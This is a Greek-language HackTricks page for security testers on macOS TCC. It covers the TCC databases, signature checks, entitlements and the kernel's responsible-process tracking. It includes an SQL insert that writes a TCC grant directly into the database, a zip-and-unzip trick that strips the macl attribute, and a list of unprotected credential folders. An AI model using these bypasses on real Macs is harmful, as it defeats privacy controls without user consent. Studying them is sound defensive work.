# macOS TCC

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>**Βασικές πληροφορίες**

Το **TCC (Transparency, Consent, and Control)** είναι ένα πρωτόκολλο ασφαλείας που επικεντρώνεται στη ρύθμιση των δικαιωμάτων των εφαρμογών. Ο κύριος ρόλος του είναι να προστατεύει ευαίσθητες λειτουργίες, όπως **οι υπηρεσίες τοποθεσίας, οι επαφές, οι φωτογραφίες, το μικρόφωνο, η κάμερα, οι λειτουργίες προσβασιμότητας και η πλήρης πρόσβαση στον δίσκο**. Απαιτώντας τη ρητή συγκατάθεση του χρήστη πριν επιτρέψει σε μια εφαρμογή να αποκτήσει πρόσβαση σε αυτά τα στοιχεία, το TCC ενισχύει το απόρρητο και τον έλεγχο των χρηστών στα δεδομένα τους.

Οι χρήστες συναντούν το TCC όταν οι εφαρμογές ζητούν πρόσβαση σε προστατευμένες λειτουργίες. Αυτό γίνεται αντιληπτό μέσω μιας προτροπής που επιτρέπει στους χρήστες να **εγκρίνουν ή να αρνηθούν την πρόσβαση**. Επιπλέον, το TCC επιτρέπει στους χρήστες να παραχωρούν πρόσβαση σε συγκεκριμένα αρχεία με άμεσες ενέργειες, όπως **τη μεταφορά και απόθεση αρχείων σε μια εφαρμογή**, διασφαλίζοντας ότι οι εφαρμογές έχουν πρόσβαση μόνο σε όσα επιτρέπονται ρητά.

![Ένα παράδειγμα προτροπής του TCC](https://rainforest.engineering/images/posts/macos-tcc/tcc-prompt.png?1620047855)

Το **TCC** το διαχειρίζεται ο **daemon** που βρίσκεται στο `/System/Library/PrivateFrameworks/TCC.framework/Support/tccd` και ρυθμίζεται στο `/System/Library/LaunchDaemons/com.apple.tccd.system.plist` (όπου καταχωρίζεται η υπηρεσία mach `com.apple.tccd.system`).

Υπάρχει μια **διεργασία tccd σε λειτουργία χρήστη** για κάθε συνδεδεμένο χρήστη, η οποία ορίζεται στο `/System/Library/LaunchAgents/com.apple.tccd.plist` και καταχωρίζει τις υπηρεσίες mach `com.apple.tccd` και `com.apple.usernotifications.delegate.com.apple.tccd`.

Εδώ μπορείτε να δείτε το tccd να εκτελείται ως σύστημα και ως χρήστης:

```bash
ps -ef | grep tcc
    0   374     1   0 Thu07PM ??         2:01.66 /System/Library/PrivateFrameworks/TCC.framework/Support/tccd system
  501 63079     1   0  6:59PM ??         0:01.95 /System/Library/PrivateFrameworks/TCC.framework/Support/tccd
```

Τα δικαιώματα **κληρονομούνται από τη γονική** εφαρμογή και η **παρακολούθηση των δικαιωμάτων** **γίνεται** με βάση το **Bundle ID** και το **Developer ID**.

### <span class="translation-source-anchor" id="tcc-databases"></span>Βάσεις δεδομένων TCC

Οι άδειες και οι αρνήσεις αποθηκεύονται στη συνέχεια σε ορισμένες βάσεις δεδομένων TCC:

- Η βάση δεδομένων ολόκληρου του συστήματος στο **`/Library/Application Support/com.apple.TCC/TCC.db`** .
  - Αυτή η βάση δεδομένων **προστατεύεται από το SIP**, επομένως μόνο μέσω παράκαμψης του SIP μπορεί να γίνει εγγραφή σε αυτήν.
- Η βάση δεδομένων TCC του χρήστη **`$HOME/Library/Application Support/com.apple.TCC/TCC.db`** για τις προτιμήσεις ανά χρήστη.
  - Αυτή η βάση δεδομένων προστατεύεται, επομένως μόνο διεργασίες με υψηλά προνόμια TCC, όπως το Full Disk Access, μπορούν να γράψουν σε αυτήν (αλλά δεν προστατεύεται από το SIP).

> [!WARNING]
> Οι παραπάνω βάσεις δεδομένων **προστατεύονται επίσης από το TCC ως προς την πρόσβαση ανάγνωσης**. Επομένως, **δεν θα μπορείτε να διαβάσετε** τη βάση δεδομένων TCC του απλού χρήστη σας, εκτός αν η ανάγνωση γίνεται από διεργασία με προνόμια TCC.
>
> Ωστόσο, να θυμάστε ότι μια διεργασία με αυτά τα υψηλά προνόμια (όπως **FDA** ή **`kTCCServiceEndpointSecurityClient`**) θα μπορεί να γράψει στη βάση δεδομένων TCC του χρήστη

- Υπάρχει μια **τρίτη** βάση δεδομένων TCC στο **`/var/db/locationd/clients.plist`** που υποδεικνύει τους clients στους οποίους επιτρέπεται η **πρόσβαση στις υπηρεσίες τοποθεσίας**.
- Το **`/Library/Application Support/com.apple.TCC/REG.db`** καταγράφει τις διαδρομές των καταχωρισμένων βάσεων δεδομένων TCC. Μια βάση δεδομένων χρήστη που έχει τοποθετηθεί εκεί ενδέχεται να απορριφθεί αν δεν είναι καταχωρισμένη· η γνώση αυτής της διαδρομής από μόνη της δεν παρέχει πρόσβαση σε καμία από τις δύο βάσεις δεδομένων.<sup>[[6]](#references)</sup>
- Το **`/Library/Application Support/com.apple.TCC/MDMOverrides.plist`** περιέχει αποφάσεις διαχείρισης του Privacy Preferences Policy Control (PPPC). Ελέγξτε το όταν μια εφαρμογή έχει άδεια που έχει χορηγηθεί μέσω διαχείρισης, αλλά απουσιάζει από τις συνηθισμένες γραμμές του `access`.<sup>[[7]](#references)</sup>
- Το αρχείο **`/Library/Apple/Library/Bundles/TCC_Compatibility.bundle/Contents/Resources/AllowApplicationsList.plist`**, που προστατεύεται από το SIP (αλλά μπορεί να διαβαστεί από οποιονδήποτε), είναι μια λίστα επιτρεπόμενων εφαρμογών που απαιτούν εξαίρεση TCC.

> [!TIP]
> Η βάση δεδομένων TCC στο **iOS** βρίσκεται στο **`/private/var/mobile/Library/TCC/TCC.db`**

> [!TIP]
> Το **περιβάλλον χρήστη του κέντρου ειδοποιήσεων** μπορεί να κάνει **αλλαγές στη βάση δεδομένων TCC του συστήματος**:
>
> ```bash
> codesign -dv --entitlements :- /System/Library/PrivateFrameworks/TCC.framework/> Support/tccd
> [..]
> com.apple.private.tcc.manager
> com.apple.rootless.storage.TCC
> ```
>
> Ωστόσο, οι χρήστες μπορούν να **επαναφέρουν τους κανόνες** με το εργαλείο γραμμής εντολών **`tccutil`**· το εργαλείο δεν διαθέτει τεκμηριωμένη λειτουργία υποβολής ερωτημάτων.<sup>[[4]](#references)</sup>

#### <span class="translation-source-anchor" id="query-the-databases"></span>Υποβολή ερωτημάτων στις βάσεις δεδομένων

{{#tabs}}
{{#tab name="user DB"}}

```bash
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db
sqlite> .schema
# Tables: admin, policies, active_policy, access, access_overrides, expired, active_policy_id
# The table access contains the permissions per services
sqlite> select service, client, auth_value, auth_reason from access;
kTCCServiceLiverpool|com.apple.syncdefaultsd|2|4
kTCCServiceSystemPolicyDownloadsFolder|com.tinyspeck.slackmacgap|2|2
kTCCServiceMicrophone|us.zoom.xos|2|2
[...]

# Check user approved permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=2;
# Check user denied permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=0;
```

{{#endtab}}

{{#tab name="system DB"}}

```bash
sqlite3 /Library/Application\ Support/com.apple.TCC/TCC.db
sqlite> .schema
# Tables: admin, policies, active_policy, access, access_overrides, expired, active_policy_id
# The table access contains the permissions per services
sqlite> select service, client, auth_value, auth_reason from access;
kTCCServiceLiverpool|com.apple.syncdefaultsd|2|4
kTCCServiceSystemPolicyDownloadsFolder|com.tinyspeck.slackmacgap|2|2
kTCCServiceMicrophone|us.zoom.xos|2|2
[...]

# Get all FDA
sqlite> select service, client, auth_value, auth_reason from access where service = "kTCCServiceSystemPolicyAllFiles" and auth_value=2;

# Check user approved permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=2;
# Check user denied permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=0;
```

{{#endtab}}
{{#endtabs}}

> [!TIP]
> Ελέγχοντας και τις δύο βάσεις δεδομένων, μπορείτε να δείτε ποιες άδειες έχουν παραχωρηθεί σε μια εφαρμογή, ποιες έχουν απορριφθεί και ποιες δεν έχει ακόμη (θα ζητήσει να της παραχωρηθούν).

- Το **`service`** είναι η αναπαράσταση της συμβολοσειράς της **άδειας** TCC
- Το **`client`** είναι το **bundle ID** ή η **διαδρομή προς το εκτελέσιμο αρχείο** στο οποίο αφορούν οι άδειες
- Το **`client_type`** υποδεικνύει αν πρόκειται για Bundle Identifier(0) ή για απόλυτη διαδρομή(1)

<details>

<summary>Πώς να το εκτελέσετε αν πρόκειται για απόλυτη διαδρομή</summary>

Απλώς εκτελέστε το **`launctl load you_bin.plist`**, με ένα plist όπως το εξής:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <!-- Label for the job -->
    <key>Label</key>
    <string>com.example.yourbinary</string>

    <!-- The path to the executable -->
    <key>Program</key>
    <string>/path/to/binary</string>

    <!-- Arguments to pass to the executable (if any) -->
    <key>ProgramArguments</key>
    <array>
        <string>arg1</string>
        <string>arg2</string>
    </array>

    <!-- Run at load -->
    <key>RunAtLoad</key>
    <true/>

    <!-- Keep the job alive, restart if necessary -->
    <key>KeepAlive</key>
    <true/>

    <!-- Standard output and error paths (optional) -->
    <key>StandardOutPath</key>
    <string>/tmp/YourBinary.stdout</string>
    <key>StandardErrorPath</key>
    <string>/tmp/YourBinary.stderr</string>
</dict>
</plist>
```

</details>

- Το **`auth_value`** μπορεί να έχει διαφορετικές τιμές: denied(0), unknown(1), allowed(2) ή limited(3).
- Το **`auth_reason`** μπορεί να λάβει τις ακόλουθες τιμές: Error(1), User Consent(2), User Set(3), System Set(4), Service Policy(5), MDM Policy(6), Override Policy(7), Missing usage string(8), Prompt Timeout(9), Preflight Unknown(10), Entitled(11), App Type Policy(12)
- Το πεδίο **csreq** υποδεικνύει πώς επαληθεύεται το εκτελέσιμο αρχείο πριν εκτελεστεί και του χορηγηθούν τα δικαιώματα TCC:

```bash
# Query to get cserq in printable hex
select service, client, hex(csreq) from access where auth_value=2;

# To decode it (https://stackoverflow.com/questions/52706542/how-to-get-csreq-of-macos-application-on-command-line):
BLOB="FADE0C000000003000000001000000060000000200000012636F6D2E6170706C652E5465726D696E616C000000000003"
echo "$BLOB" | xxd -r -p > terminal-csreq.bin
csreq -r- -t < terminal-csreq.bin

# To create a new one (https://stackoverflow.com/questions/52706542/how-to-get-csreq-of-macos-application-on-command-line):
REQ_STR=$(codesign -d -r- /Applications/Utilities/Terminal.app/ 2>&1 | awk -F ' => ' '/designated/{print $2}')
echo "$REQ_STR" | csreq -r- -b /tmp/csreq.bin
REQ_HEX=$(xxd -p /tmp/csreq.bin  | tr -d '\n')
echo "X'$REQ_HEX'"
```

- Για περισσότερες πληροφορίες σχετικά με τα **άλλα πεδία** του πίνακα, [**συμβουλευτείτε αυτήν την ανάρτηση ιστολογίου**](https://www.rainforestqa.com/blog/macos-tcc-db-deep-dive).<sup>[[1]](#references)</sup>

Μπορείτε επίσης να ελέγξετε τις **ήδη εκχωρημένες άδειες** σε εφαρμογές στο `System Preferences --> Security & Privacy --> Privacy --> Files and Folders`.

> [!TIP]
> Οι χρήστες μπορούν να **επαναφέρουν** τους κανόνες χρησιμοποιώντας το **`tccutil`**, αλλά πρέπει να εξετάσουν τις βάσεις δεδομένων για να ελέγξουν ποιες άδειες έχουν εκχωρηθεί.<sup>[[4]](#references)</sup>

#### <span class="translation-source-anchor" id="reset-tcc-permissions"></span>Επαναφορά αδειών TCC

```bash
# You can reset all the permissions given to an application with
tccutil reset All app.some.id

# Reset the permissions granted to all apps
tccutil reset All
```

#### <span class="translation-source-anchor" id="identify-apple-events-sender-and-target-grants"></span>Εντοπίστε τις άδειες Apple Events ανά αποστολέα και στόχο

Μια άδεια Automation είναι απόφαση **από αποστολέα προς στόχο**, όχι άδεια ελέγχου κάθε εφαρμογής. Αν έχετε πρόσβαση στη βάση δεδομένων του χρήστη, καταγράψτε τα επιτρεπόμενα ζεύγη αποστολέα και στόχου πριν δοκιμάσετε τις διαδικασίες [Apple Events](macos-apple-events.md) ή Finder παρακάτω. Το `csreq` προσδιορίζει τον αποστολέα και το `indirect_object_code_identity` προσδιορίζει τον στόχο· αποκωδικοποιήστε κάθε μη κενό blob με τη μέθοδο `csreq` που περιγράφεται παραπάνω.<sup>[[1]](#references)</sup>

```bash
sqlite3 "$HOME/Library/Application Support/com.apple.TCC/TCC.db" \
  "SELECT client, indirect_object_identifier AS target, \
          hex(csreq) AS sender_req, \
          hex(indirect_object_code_identity) AS target_req \
   FROM access WHERE service='kTCCServiceAppleEvents' AND auth_value=2;"
```

### <span class="translation-source-anchor" id="tcc-signature-checks"></span>Έλεγχοι υπογραφής TCC

Η **βάση δεδομένων** TCC αποθηκεύει το **Bundle ID** της εφαρμογής, αλλά **αποθηκεύει** επίσης **πληροφορίες** σχετικά με την **υπογραφή**, ώστε να **εξασφαλίζει** ότι η εφαρμογή που ζητά να χρησιμοποιήσει μια άδεια είναι η σωστή.

```bash
# From sqlite
sqlite> select service, client, hex(csreq) from access where auth_value=2;
#Get csreq

# From bash
echo FADE0C00000000CC000000010000000600000007000000060000000F0000000E000000000000000A2A864886F763640601090000000000000000000600000006000000060000000F0000000E000000010000000A2A864886F763640602060000000000000000000E000000000000000A2A864886F7636406010D0000000000000000000B000000000000000A7375626A6563742E4F550000000000010000000A364E33385657533542580000000000020000001572752E6B656570636F6465722E54656C656772616D000000 | xxd -r -p - > /tmp/telegram_csreq.bin
## Get signature checks
csreq -t -r /tmp/telegram_csreq.bin
(anchor apple generic and certificate leaf[field.1.2.840.113635.100.6.1.9] /* exists */ or anchor apple generic and certificate 1[field.1.2.840.113635.100.6.2.6] /* exists */ and certificate leaf[field.1.2.840.113635.100.6.1.13] /* exists */ and certificate leaf[subject.OU] = "6N38VWS5BX") and identifier "ru.keepcoder.Telegram"
```

> [!WARNING]
> Επομένως, άλλες εφαρμογές που χρησιμοποιούν το ίδιο όνομα και bundle ID δεν θα μπορούν να χρησιμοποιήσουν τις άδειες που έχουν χορηγηθεί σε άλλες εφαρμογές.

### <span class="translation-source-anchor" id="entitlements--tcc-permissions"></span>Entitlements και δικαιώματα TCC

Μια άδεια TCC δεν παρακάμπτει τους περιορισμούς του **App Sandbox**. Μια εφαρμογή-πελάτης κάμερας που εκτελείται σε sandbox χρειάζεται το `com.apple.security.device.camera`. Η Apple παρέχει αυτή τη δυνατότητα και για εφαρμογές Hardened Runtime. Κανένα από τα δύο entitlements δεν παρακάμπτει τη χωριστή προτροπή για συγκατάθεση του χρήστη. Μη θεωρείτε το sandbox entitlement ανεπιφύλακτη προϋπόθεση για κάθε διεργασία που δεν εκτελείται σε sandbox. Όταν ένα αίτημα αποτυγχάνει, ελέγξτε τόσο τα entitlements του εκτελέσιμου αρχείου όσο και την υπεύθυνη εφαρμογή.<sup>[[8]](#references)[[9]](#references)</sup>

Σημειώστε ότι τα entitlements είναι αρχεία plist και αποτελούν μέρος της υπογραφής κώδικα, όπου κατακερματίζονται επιπλέον μέσω ειδικών θέσεων. Μπορούν να ελεγχθούν είτε στον πυρήνα από κώδικα του πυρήνα είτε από κώδικα χώρου χρήστη με χρήση του `csops(#169)` ή του `csops_audittoken(#170)`.

Ωστόσο, για να **αποκτήσουν πρόσβαση** σε **ορισμένους φακέλους του χρήστη**, όπως οι `~/Desktop`, `~/Downloads` και `~/Documents`, οι εφαρμογές **δεν χρειάζεται** να διαθέτουν συγκεκριμένα **entitlements.** Το σύστημα θα διαχειριστεί την πρόσβαση χωρίς να απαιτείται ενέργεια από την εφαρμογή και θα **ζητήσει την άδεια του χρήστη** όταν χρειάζεται.

- [https://newosxbook.com/ent.php](https://newosxbook.com/ent.php)

Οι εφαρμογές της Apple **δεν θα εμφανίσουν προτροπές**. Διαθέτουν **εκ των προτέρων χορηγημένα δικαιώματα** στη λίστα των **entitlements** τους, πράγμα που σημαίνει ότι **δεν θα εμφανίσουν ποτέ αναδυόμενο παράθυρο** **ούτε** θα εμφανιστούν σε κάποια από τις **βάσεις δεδομένων TCC.** Για παράδειγμα:

```bash
codesign -dv --entitlements :- /System/Applications/Calendar.app
[...]
<key>com.apple.private.tcc.allow</key>
<array>
    <string>kTCCServiceReminders</string>
    <string>kTCCServiceCalendar</string>
    <string>kTCCServiceAddressBook</string>
</array>
```

Αυτό θα αποτρέψει το Calendar από το να ζητήσει από τον χρήστη πρόσβαση στις υπενθυμίσεις, στο ημερολόγιο και στο βιβλίο διευθύνσεων.

> [!TIP]
> Πέρα από την επίσημη τεκμηρίωση για τα entitlements, μπορείτε επίσης να βρείτε ανεπίσημες **ενδιαφέρουσες πληροφορίες για τα entitlements στο** [**https://newosxbook.com/ent.jl**](https://newosxbook.com/ent.jl)

Ορισμένα δικαιώματα TCC είναι τα εξής: kTCCServiceAppleEvents, kTCCServiceCalendar, kTCCServicePhotos... Δεν υπάρχει δημόσια λίστα που να τα ορίζει όλα, αλλά μπορείτε να δείτε αυτή τη [**λίστα γνωστών δικαιωμάτων**](https://www.rainforestqa.com/blog/macos-tcc-db-deep-dive#service).<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="sensitive-unprotected-places"></span>Ευαίσθητες τοποθεσίες χωρίς προστασία

- $HOME (το ίδιο)
- $HOME/.ssh, $HOME/.aws, κ.λπ.
- /tmp

### <span class="translation-source-anchor" id="user-intent--comapplemacl"></span>Πρόθεση χρήστη / com.apple.macl

Όπως αναφέρθηκε προηγουμένως, είναι δυνατό να **παραχωρήσετε σε μια εφαρμογή πρόσβαση σε ένα αρχείο σύροντας και αποθέτοντάς το σε αυτήν**. Αυτή η πρόσβαση δεν θα καταγραφεί σε καμία βάση δεδομένων TCC, αλλά ως **εκτεταμένο** **χαρακτηριστικό του αρχείου**. Αυτό το χαρακτηριστικό θα **αποθηκεύσει το UUID** της εφαρμογής στην οποία επιτρέπεται η πρόσβαση:<sup>[[2]](#references)</sup>

```bash
xattr Desktop/private.txt
com.apple.macl

# Check extra access to the file
## Script from https://gist.githubusercontent.com/brunerd/8bbf9ba66b2a7787e1a6658816f3ad3b/raw/34cabe2751fb487dc7c3de544d1eb4be04701ac5/maclTrack.command
macl_read Desktop/private.txt
Filename,Header,App UUID
"Desktop/private.txt",0300,769FD8F1-90E0-3206-808C-A8947BEBD6C3

# Get the UUID of the app
otool -l /System/Applications/Utilities/Terminal.app/Contents/MacOS/Terminal| grep uuid
    uuid 769FD8F1-90E0-3206-808C-A8947BEBD6C3
```

> [!TIP]
> Είναι αξιοσημείωτο ότι το γνώρισμα **`com.apple.macl`** το διαχειρίζεται το **Sandbox**, όχι το tccd.
>
> Σημειώστε επίσης ότι, αν μεταφέρετε σε άλλον υπολογιστή ένα αρχείο που επιτρέπει το UUID μιας εφαρμογής στον υπολογιστή σας, δεν θα παραχωρήσει πρόσβαση σε αυτή την εφαρμογή, επειδή η ίδια εφαρμογή θα έχει διαφορετικά UIDs.

Το εκτεταμένο γνώρισμα `com.apple.macl` **δεν μπορεί να αφαιρεθεί** όπως άλλα εκτεταμένα γνωρίσματα, επειδή **προστατεύεται από το SIP**. Ωστόσο, όπως [**εξηγείται σε αυτή την ανάρτηση**](https://www.brunerd.com/blog/2020/01/07/track-and-tackle-com-apple-macl/), είναι δυνατό να το απενεργοποιήσετε **συμπιέζοντας** το αρχείο σε zip, **διαγράφοντάς** το και **αποσυμπιέζοντάς** το.<sup>[[3]](#references)</sup>






## <span class="translation-source-anchor" id="xnu-responsible-process-mechanism"></span>Μηχανισμός υπεύθυνης διεργασίας του XNU

Στο macOS/iOS, ο μηχανισμός **υπεύθυνης διεργασίας** είναι ένα κρίσιμο χαρακτηριστικό ασφαλείας που χρησιμοποιείται από το πλαίσιο **TCC (Διαφάνεια, Συναίνεση και Έλεγχος)** και άλλα συστήματα ασφαλείας για την παρακολούθηση της διεργασίας που είναι τελικά υπεύθυνη για μια ενέργεια, ακόμη και μέσα από αλυσίδες θυγατρικών διεργασιών.

Όταν το TCC ελέγχει δικαιώματα (π.χ. για κάμερα, μικρόφωνο, τοποθεσία), δεν ελέγχει πάντα την άμεση διεργασία που υποβάλλει το αίτημα. Αντίθετα, ελέγχει την **υπεύθυνη διεργασία** — συνήθως την εφαρμογή GUI που ξεκίνησε την ενέργεια, ακόμη κι αν το πραγματικό αίτημα προέρχεται από μια βοηθητική διεργασία ή έναν daemon.

Για να προσδιορίσετε την εφαρμογή στην οποία αποδίδεται πράγματι ένα αίτημα, παρακολουθήστε σε συνεχή ροή τα μηνύματα `AttributionChain` του TCC ενώ ενεργοποιείτε την προστατευμένη λειτουργία. Αυτό είναι πιο αξιόπιστο από το να εκχωρήσετε άδεια στο βοηθητικό εκτελέσιμο απλώς επειδή εκείνο πραγματοποίησε την κλήση API. Συγκρίνετε την αναφερόμενη ταυτότητα με το bundle ID ή τη διαδρομή και την απαίτηση υπογραφής στη σχετική εγγραφή `access`.<sup>[[10]](#references)</sup>

```bash
log stream --debug --predicate 'subsystem == "com.apple.TCC" AND eventMessage BEGINSWITH "AttributionChain"'
```

<details>
<summary>Πώς ορίζεται η υπεύθυνη διεργασία</summary>

### <span class="translation-source-anchor" id="process-structure-fields"></span>Πεδία δομής διεργασίας

Κάθε διεργασία στο XNU διατηρεί δύο βασικά αναγνωριστικά UUID:

```c
// From bsd/sys/proc_internal.h
struct proc {
    // ...
    pid_t   p_responsible_pid;          // PID of the responsible process
    uint8_t p_uuid[16];                 // UUID from LC_UUID load command (self)
    uint8_t p_responsible_uuid[16];     // UUID of pid responsible for this process
    // ...
};
```

- **`p_uuid`**: Το UUID της ίδιας της διεργασίας (από την εντολή φόρτωσης `LC_UUID` του δυαδικού της αρχείου Mach-O)
- **`p_responsible_pid`**: Το PID της υπεύθυνης διεργασίας
- **`p_responsible_uuid`**: Το UUID της υπεύθυνης διεργασίας (διατηρείται ακόμη και μετά τον τερματισμό αυτής της διεργασίας)

### <span class="translation-source-anchor" id="how-responsible-process-is-set"></span>Πώς ορίζεται η υπεύθυνη διεργασία

1. **Κατά τη δημιουργία διεργασίας (Fork)**

Όταν δημιουργείται μια νέα διεργασία μέσω `fork()` ή `posix_spawn()`, η υπεύθυνη διεργασία κληρονομείται από τη γονική διεργασία (η κλήση συστήματος `exec()` επαναχρησιμοποιεί την υπάρχουσα δομή `proc`, οπότε αυτό το βήμα δεν επαναλαμβάνεται εκεί):

**Τοποθεσία**: `bsd/kern/kern_fork.c:1053`

```c
// In fork1_internal() - called during all process creation
proc_set_responsible_pid(child_proc, parent_proc->p_responsible_pid);
```

**Βασικά σημεία:**
- Οι θυγατρικές διεργασίες **κληρονομούν** το `p_responsible_pid` της γονικής διεργασίας
- Αυτό δημιουργεί μια **αλυσίδα ευθύνης** σε όλη την ιεραρχία των διεργασιών
- Η υπεύθυνη διεργασία συνήθως παραπέμπει στην αρχική εφαρμογή GUI

2. **Η βασική συνάρτηση: `proc_set_responsible_pid()`**

**Τοποθεσία**: `bsd/kern/kern_proc.c:4817-4831`

```c
void
proc_set_responsible_pid(proc_t target_proc, pid_t responsible_pid)
{
    target_proc->p_responsible_pid = responsible_pid;
    
    if (responsible_pid >= 0) {
        proc_t responsible_proc = proc_find(responsible_pid);
        if (responsible_proc != PROC_NULL) {
            // Copy the responsible process's UUID for persistent identification
            proc_getexecutableuuid(responsible_proc, 
                target_proc->p_responsible_uuid, 
                sizeof(target_proc->p_responsible_uuid));
            proc_rele(responsible_proc);
        }
    }
    return;
}
```

**Τι κάνει αυτή η συνάρτηση:**
1. **Ορίζει το PID της υπεύθυνης διεργασίας** στη διεργασία-στόχο
2. **Αναζητά την υπεύθυνη διεργασία** χρησιμοποιώντας το `proc_find()` (αυξάνει τον μετρητή αναφορών)
3. **Αντιγράφει το UUID** από το `p_uuid` της υπεύθυνης διεργασίας στο `p_responsible_uuid` της διεργασίας-στόχου
4. **Αποδεσμεύει την αναφορά** με το `proc_rele()` (μειώνει τον μετρητή αναφορών)

3. **Γιατί αποθηκεύονται τόσο το PID όσο και το UUID;**

Η προσέγγιση της διπλής αποθήκευσης λύνει ένα κρίσιμο πρόβλημα:

| Πεδίο | Σκοπός | Πρόβλημα | Λύση |
|-------|---------|---------|----------|
| `p_responsible_pid` | Γρήγορη αναζήτηση της τρέχουσας διεργασίας | Το PID μπορεί να επαναχρησιμοποιηθεί μετά τον τερματισμό της διεργασίας | Χρησιμοποιείται για την αναζήτηση ενεργής διεργασίας |
| `p_responsible_uuid` | Μόνιμη ταυτοποίηση | Παραμένει διαθέσιμο μετά τον τερματισμό της διεργασίας | Χρησιμοποιείται για ελέγχους ασφαλείας και ελεγκτική καταγραφή |

**Το πρόβλημα**: Αν η υπεύθυνη διεργασία τερματιστεί πριν από τη θυγατρική, το PID μπορεί να επαναχρησιμοποιηθεί και να εκχωρηθεί σε μια εντελώς διαφορετική διεργασία.

**Η λύση**: Το UUID είναι αμετάβλητο και ταυτοποιεί μοναδικά το συγκεκριμένο εκτελέσιμο αρχείο που ήταν υπεύθυνο, ακόμη και μετά τον τερματισμό του.

### <span class="translation-source-anchor" id="process-creation-flow"></span>Ροή δημιουργίας διεργασίας

```
┌─────────────────────────────────────────────────────────────┐
│ Parent Process (e.g., Safari)                               │
│ p_uuid: A155B8BB-7F2C-3EBA-AE7D-60A1F2CDEF81              │
│ p_responsible_pid: 1234 (points to itself)                 │
│ p_responsible_uuid: A155B8BB-7F2C-3EBA-AE7D-60A1F2CDEF81  │
└─────────────────────┬───────────────────────────────────────┘
                      │
                      │ fork() / posix_spawn()
                      ▼
         ┌────────────────────────────┐
         │ kern_fork.c:fork1_internal │
         │                            │
         │ proc_set_responsible_pid(  │
         │   child_proc,              │
         │   parent->p_responsible_pid│
         │ );                         │
         └────────────┬───────────────┘
                      │
                      ▼
         ┌────────────────────────────┐
         │ proc_set_responsible_pid() │
         │                            │
         │ 1. Set p_responsible_pid   │
         │ 2. Find responsible proc   │
         │ 3. Copy UUID               │
         │ 4. Release reference       │
         └────────────┬───────────────┘
                      │
                      ▼
┌─────────────────────────────────────────────────────────────┐
│ Child Process (e.g., SafariHelper)                          │
│ p_uuid: B266C9DD-8E3F-4AAA-9F1E-71D2E3CDEF82              │
│ p_responsible_pid: 1234 (inherited from parent)            │
│ p_responsible_uuid: A155B8BB-7F2C-3EBA-AE7D-60A1F2CDEF81  │
│                     (copied from Safari)                    │
└─────────────────────────────────────────────────────────────┘
```

### <span class="translation-source-anchor" id="uuid-source-lc_uuid-load-command"></span>Προέλευση του UUID: εντολή φόρτωσης LC_UUID

Το UUID που αποθηκεύεται στο `p_uuid` προέρχεται από την **εντολή φόρτωσης `LC_UUID` του εκτελέσιμου Mach-O**:

1. **Χρόνος μεταγλώττισης**

```bash
# When linking, the linker (ld) generates a unique UUID
$ ld -o myapp myapp.o
# Embedded in the Mach-O binary as LC_UUID load command
```

2. **Χρόνος εκτέλεσης**

**Τοποθεσία**: `bsd/kern/mach_loader.c:2393-2413`

```c
static load_return_t
load_uuid(struct uuid_command *uulp, char *command_end, load_result_t *result)
{
    if ((uulp->cmdsize < sizeof(struct uuid_command)) ||
        (((char *)uulp + sizeof(struct uuid_command)) > command_end)) {
        return LOAD_BADMACHO;
    }

    // Extract UUID from LC_UUID load command
    memcpy(&result->uuid[0], &uulp->uuid[0], sizeof(result->uuid));
    return LOAD_SUCCESS;
}
```

3. **Αποθηκεύεται στη δομή της διεργασίας**

**Τοποθεσία**: `bsd/kern/kern_exec.c:2281`

```c
// After loading the Mach-O binary during exec()
proc_setexecutableuuid(p, &load_result.uuid[0]);
```

**Τοποθεσία**: `bsd/kern/kern_proc.c:1912-1915`

```c
void
proc_setexecutableuuid(proc_t p, const unsigned char *uuid)
{
    memcpy(p->p_uuid, uuid, sizeof(p->p_uuid));
}
```
</details>


## <span class="translation-source-anchor" id="tcc-privesc--bypasses"></span>Ανύψωση προνομίων και παρακάμψεις TCC

### <span class="translation-source-anchor" id="insert-into-tcc"></span>Εισαγωγή στο TCC

Αν κάποια στιγμή αποκτήσετε πρόσβαση εγγραφής σε μια βάση δεδομένων TCC, μπορείτε να χρησιμοποιήσετε κάτι όπως το παρακάτω για να προσθέσετε μια καταχώριση (αφαιρέστε τα σχόλια):

<details>

<summary>Παράδειγμα εισαγωγής στο TCC</summary>

```sql
INSERT INTO access (
    service,
    client,
    client_type,
    auth_value,
    auth_reason,
    auth_version,
    csreq,
    policy_id,
    indirect_object_identifier_type,
    indirect_object_identifier,
    indirect_object_code_identity,
    flags,
    last_modified,
    pid,
    pid_version,
    boot_uuid,
    last_reminded
) VALUES (
    'kTCCServiceSystemPolicyDesktopFolder', -- service
    'com.googlecode.iterm2', -- client
    0, -- client_type (0 - bundle id)
    2, -- auth_value  (2 - allowed)
    3, -- auth_reason (3 - "User Set")
    1, -- auth_version (always 1)
    X'FADE0C00000000C40000000100000006000000060000000F0000000200000015636F6D2E676F6F676C65636F64652E697465726D32000000000000070000000E000000000000000A2A864886F7636406010900000000000000000006000000060000000E000000010000000A2A864886F763640602060000000000000000000E000000000000000A2A864886F7636406010D0000000000000000000B000000000000000A7375626A6563742E4F550000000000010000000A483756375859565137440000', -- csreq is a BLOB, set to NULL for now
    NULL, -- policy_id
    NULL, -- indirect_object_identifier_type
    'UNUSED', -- indirect_object_identifier - default value
    NULL, -- indirect_object_code_identity
    0, -- flags
    strftime('%s', 'now'), -- last_modified with default current timestamp
    NULL, -- assuming pid is an integer and optional
    NULL, -- assuming pid_version is an integer and optional
    'UNUSED', -- default value for boot_uuid
    strftime('%s', 'now') -- last_reminded with default current timestamp
);
```

</details>

### <span class="translation-source-anchor" id="tcc-payloads"></span>Payloads TCC

Αν καταφέρατε να αποκτήσετε πρόσβαση σε μια εφαρμογή με ορισμένα δικαιώματα TCC, δείτε την ακόλουθη σελίδα με payloads TCC για να τα εκμεταλλευτείτε:


{{#ref}}
macos-tcc-payloads.md
{{#endref}}

### Apple Events

